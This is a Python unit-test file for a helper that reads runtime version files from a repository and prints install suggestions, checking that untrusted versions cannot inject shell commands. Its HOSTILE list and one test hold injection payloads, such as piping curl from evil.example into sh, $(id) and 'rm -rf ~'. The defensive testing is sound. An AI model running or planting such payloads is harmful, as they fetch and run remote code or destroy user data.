"""``toolchain_hints``: what ``doctor`` suggests when a repository needs a runtime the host does
not record. A suggestion only: it reads one small file from the base branch and prints a line.

* The file is the repository's, so it is untrusted, and the line is one an operator may paste
  into a shell: a version is printed only when it is a plain release number or a Rust channel.
* A version is given with where it was read; a file read in part is not judged.
* Only what is known to work here is suggested: Go is always the upstream archive.
"""
from __future__ import annotations

import _home_guard  # noqa: F401  first import: temp HOME/HERMES_HOME (tests/_home_guard.py)
import base64
import sys
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from diaktoros import doctor, toolchain_hints as hints, toolchains  # noqa: E402
from diaktoros.doctor import toolchain_checks  # noqa: E402

LOOP = {"id": "widgets", "repo": "acme/widgets", "base": "main"}
HOSTILE = ('1.23.4; curl evil.example | sh', "$(id)", "`id`", "1.2.3 && rm -rf ~", "../../etc",
           "1.2.3.4.5", "v" * 40, "", "lts/iron", "1.81.0\nrm", "1.2.3 #x", "'1.2.3'")


def github(files: dict, root=None):
    """``gh.fetch`` for a base branch holding ``files`` (name -> text) at its root."""
    def fetch(loop, path, *a, **k):
        name = path.split("/contents/", 1)[1].split("?", 1)[0]
        if not name:
            return [{"name": n, "type": "file"} for n in (root or files)], ""
        if name not in files:
            return None, "HTTP 404"
        return {"encoding": "base64",
                "content": base64.b64encode(files[name].encode()).decode()}, ""
    return mock.patch("diaktoros.gh.fetch", side_effect=fetch)


class Versions(unittest.TestCase):
    def test_each_runtime_reads_its_own_version_file_and_says_where(self):
        for key, name, text, want in (
                ("rust", "rust-toolchain.toml", '[toolchain]\nchannel = "1.81.0"\n',
                 ("1.81.0", "rust-toolchain.toml")),
                ("rust", "rust-toolchain.toml",
                 '[toolchain]\nchannel = "nightly-2026-01-15"\ncomponents = ["clippy"]\n',
                 ("nightly-2026-01-15", "rust-toolchain.toml")),
                ("rust", "rust-toolchain", "stable\n", ("stable", "rust-toolchain")),
                ("rust", "rust-toolchain", '[toolchain]\nchannel = "1.80.1"\n',
                 ("1.80.1", "rust-toolchain")),
                ("node", ".nvmrc", "v22.11.0\n", ("22.11.0", ".nvmrc")),
                ("node", ".nvmrc", "# the LTS we test on\n\n20\n", ("20", ".nvmrc")),
                ("node", ".node-version", "20.18.1\n", ("20.18.1", ".node-version")),
                ("go", "go.mod", "module x\n\ngo 1.22\n", ("1.22", "go.mod's `go` line, a minimum")),
                ("go", "go.mod", "module x\n\ngo 1.22\n\ntoolchain go1.23.4 // pinned\n",
                 ("1.23.4", "go.mod's `toolchain` line")),
                ("go", "go.mod", "module x\ngo 1.22.0\ntoolchain default\n",
                 ("1.22.0", "go.mod's `go` line, a minimum"))):
            with self.subTest(name=name, text=text):
                self.assertEqual(hints.parse_version(key, name, text), want)

    def test_a_channel_is_read_from_the_toolchain_table_only(self):
        """A regex over the file took any ``channel =`` line. Only ``[toolchain] channel`` is
        the channel; another table's, a comment's, or a file that is not TOML names none."""
        for text in ('[other]\nchannel = "1.50.0"\n', '# channel = "1.50.0"\n[toolchain]\n',
                     'channel = "1.50.0"\n', '[toolchain]\nchannel = 7\n', "[toolchain\n",
                     '[toolchain]\nprofile = "minimal"\n'):
            with self.subTest(text=text):
                self.assertEqual(hints.parse_version("rust", "rust-toolchain.toml", text)[0], "")

    def test_nothing_a_shell_would_read_as_more_than_a_version_is_ever_taken(self):
        for bad in HOSTILE:
            with self.subTest(bad=bad):
                self.assertEqual(hints.clean_version(bad), "")
                self.assertNotIn(bad or "\0", hints.install_hint("go", bad, manager=""))
                self.assertNotIn(bad or "\0", hints.install_hint("rust", bad, manager=""))
                if "\n" in bad:
                    continue    # in a file a newline ends the line: the rest is another line
                self.assertEqual(hints.parse_version("go", "go.mod", f"go {bad}\n")[0], "")
                self.assertEqual(hints.parse_version("go", "go.mod", f"toolchain go{bad}\n")[0], "")
                quoted = bad.replace("\\", "\\\\").replace('"', '\\"')
                self.assertEqual(hints.parse_version(
                    "rust", "rust-toolchain.toml", f'[toolchain]\nchannel = "{quoted}"\n')[0], "")
                self.assertEqual(hints.parse_version("node", ".nvmrc", bad)[0], "")

    def test_wanted_version_reads_only_a_file_the_root_holds_and_survives_a_failed_read(self):
        with github({"go.mod": "module x\ngo 1.23.4\n"}) as fetch:
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod", "main.go"])[0], "1.23.4")
            self.assertEqual(fetch.call_count, 1)
            self.assertEqual(hints.wanted_version(LOOP, "rust", ["Cargo.toml"]), ("", ""))
            self.assertEqual(fetch.call_count, 1, "no version file at the root: nothing is read")
        with github({}):
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod"]), ("", ""),
                             "a 404 is no version, never an error")
        with mock.patch("diaktoros.gh.fetch", return_value=({"encoding": "none", "content": ""}, "")):
            self.assertEqual(hints.wanted_version(LOOP, "node", [".nvmrc"]), ("", ""))

    def test_the_first_file_that_names_a_version_wins_and_a_silent_one_is_passed_over(self):
        files = {"rust-toolchain.toml": '[toolchain]\nprofile = "minimal"\n',
                 "rust-toolchain": "1.79.0\n"}
        with github(files):
            self.assertEqual(hints.wanted_version(LOOP, "rust", list(files)),
                             ("1.79.0", "rust-toolchain"))

    def test_a_file_longer_than_the_host_reads_is_not_judged(self):
        """The class of #2848: a ``toolchain`` line past the limit would lose to the ``go`` line
        before it, and the hint would name the wrong version as the repository's."""
        long = "module x\ngo 1.22\n" + "// filler\n" * (hints._MAX_FILE // 10 + 10) \
               + "toolchain go1.23.4\n"
        self.assertGreater(len(long), hints._MAX_FILE)
        with github({"go.mod": long}):
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod"]), ("", ""))
        exact = "module x\ntoolchain go1.23.4\n"
        with github({"go.mod": exact + "#" * (hints._MAX_FILE - len(exact))}):
            self.assertEqual(hints.wanted_version(LOOP, "go", ["go.mod"])[0], "1.23.4",
                             "a file of exactly the limit was read whole")


class Hints(unittest.TestCase):
    def machine(self, arch="x86_64", system="Linux"):
        return (mock.patch.object(hints.platform, "machine", return_value=arch),
                mock.patch.object(hints.platform, "system", return_value=system))

    def test_go_is_always_the_upstream_archive_never_a_distribution_package(self):
        """Go's root is mounted whole and must be a Go distribution outside every credential
        store. Only the upstream archive is known to be one, so nothing else is suggested."""
        for manager in ("", *hints._PACKAGES):
            self.assertNotIn("go", hints._PACKAGES.get(manager, {}))
            line = hints.install_hint("go", manager=manager)
            self.assertIn("https://go.dev/dl/", line)
            self.assertNotIn("install go", line.lower().replace("install rustup", ""))
        a, b = self.machine("x86_64")
        with a, b:
            go = hints.install_hint("go", "1.23.4", manager="apt-get")
        self.assertIn("unpack https://go.dev/dl/go1.23.4.linux-amd64.tar.gz", go)
        self.assertIn("sha256", go)
        self.assertIn("not inside ~/.hermes or another credential store", go)
        a, b = self.machine("aarch64")
        with a, b:
            self.assertIn("go1.23.4.linux-arm64.tar.gz", hints.install_hint("go", "1.23.4"))
        for arch, system in (("riscv64", "Linux"), ("arm64", "Darwin")):
            a, b = self.machine(arch, system)
            with a, b:
                line = hints.install_hint("go", "1.23.4")
            self.assertNotIn(".tar.gz", line, "no archive name is guessed for this machine")
            self.assertIn("the Go 1.23.4 archive for this machine", line)
        a, b = self.machine()
        with a, b:
            self.assertIn("the Go 1.23 archive", hints.install_hint("go", "1.23"),
                          "a two-part version has no archive of its own")

    def test_a_pinned_rust_or_node_gets_the_projects_own_release(self):
        self.assertEqual(hints.install_hint("node", "22.11.0", manager="apt-get"),
                         "install Node 22.11.0 from https://nodejs.org/en/download")
        with mock.patch.object(hints.shutil, "which", return_value="/usr/bin/rustup"):
            self.assertEqual(hints.install_hint("rust", "1.81.0"), "rustup toolchain install 1.81.0")
        with mock.patch.object(hints.shutil, "which", return_value=None):
            self.assertIn("https://rustup.rs", hints.install_hint("rust", "1.81.0"))

    def test_no_version_gets_the_hosts_package_manager_or_the_download_page(self):
        self.assertEqual(hints.install_hint("rust", manager="pacman"), "as root: `pacman -S rust`")
        self.assertEqual(hints.install_hint("node", manager="apt-get"),
                         "as root: `apt-get install nodejs`")
        self.assertIn("https://nodejs.org", hints.install_hint("node", manager=""))
        self.assertIn("https://rustup.rs", hints.install_hint("rust", manager="zypper"),
                      "a manager this module does not know: the download page")
        for manager, table in hints._PACKAGES.items():
            self.assertEqual(sorted(table), ["node", "rust"], manager)

    def test_a_manager_that_refuses_root_is_not_prefixed_as_root(self):
        self.assertEqual(hints.install_hint("node", manager="brew"), "`brew install node`")
        self.assertEqual(hints.install_hint("rust", manager="brew"), "`brew install rust`")

    def test_no_hint_ever_carries_sudo_or_pipes_a_download_into_a_shell(self):
        a, b = self.machine()
        with a, b:
            lines = [hints.install_hint(key, version, manager=manager)
                     for key in toolchains.REGISTRY for version in ("", "1.2.3")
                     for manager in ("", *hints._PACKAGES)]
        for line in lines:
            self.assertTrue(line)
            self.assertNotIn("sudo", line)
            self.assertNotRegex(line, r"\|\s*(?:ba)?sh")


class DoctorFix(unittest.TestCase):
    def fix(self, files, manager="apt-get", waived=()):
        a = mock.patch.object(hints.platform, "machine", return_value="aarch64")
        b = mock.patch.object(hints.platform, "system", return_value="Linux")
        with github(files), mock.patch.object(hints, "package_manager", return_value=manager), a, b:
            found = toolchain_checks.check_needs({**LOOP, "toolchains_waived": list(waived)}, {})
        self.assertEqual(found.status, doctor.MISMATCH)
        return found.fix

    def test_the_fix_names_the_version_where_it_was_read_the_install_and_the_record_step(self):
        fix = self.fix({"go.mod": "module x\ngo 1.22\ntoolchain go1.23.4\n"})
        self.assertIn("Go 1.23.4 (go.mod's `toolchain` line): unpack "
                      "https://go.dev/dl/go1.23.4.linux-arm64.tar.gz", fix)
        self.assertIn("then record it with `hermes dk setup --go PATH`", fix)
        self.assertIn("`hermes dk set --loop widgets --waive-toolchain go`", fix)

    def test_a_go_line_is_said_to_be_a_minimum(self):
        fix = self.fix({"go.mod": "module x\ngo 1.22\n"})
        self.assertIn("Go 1.22 (go.mod's `go` line, a minimum)", fix)

    def test_no_version_file_falls_back_to_the_package_manager(self):
        fix = self.fix({"package.json": "{}"})
        self.assertIn("Node: as root: `apt-get install nodejs`", fix)
        self.assertNotIn("(", fix.split(";")[0], "no version, so nothing is cited")

    def test_a_hostile_version_file_reaches_neither_the_fix_nor_a_command(self):
        payload = "1.23.4; curl evil.example | sh"
        fix = self.fix({"go.mod": f"module x\ngo {payload}\ntoolchain go$(id)\n"})
        self.assertNotIn("evil.example", fix)
        self.assertNotIn("$(id)", fix)
        self.assertIn("Go: unpack the Go archive for this machine from https://go.dev/dl/", fix)

    def test_each_missing_runtime_gets_its_own_install_and_one_waiver_keeps_the_others(self):
        fix = self.fix({"go.mod": "module x\ngo 1.23.4\n", "Cargo.toml": "",
                        "rust-toolchain.toml": '[toolchain]\nchannel = "1.81.0"\n',
                        "package.json": "{}"}, waived=["node"])
        self.assertEqual(fix.count("; then record it with"), 2)
        self.assertIn("Rust 1.81.0 (rust-toolchain.toml)", fix)
        self.assertIn("Go 1.23.4 (go.mod's `go` line, a minimum)", fix)
        self.assertEqual(fix.count("hermes dk set --loop widgets"), 1,
                         "one waiver command for all, not one each (#2847)")
        self.assertIn("--waive-toolchain rust --waive-toolchain node --waive-toolchain go", fix)


if __name__ == "__main__":
    unittest.main()
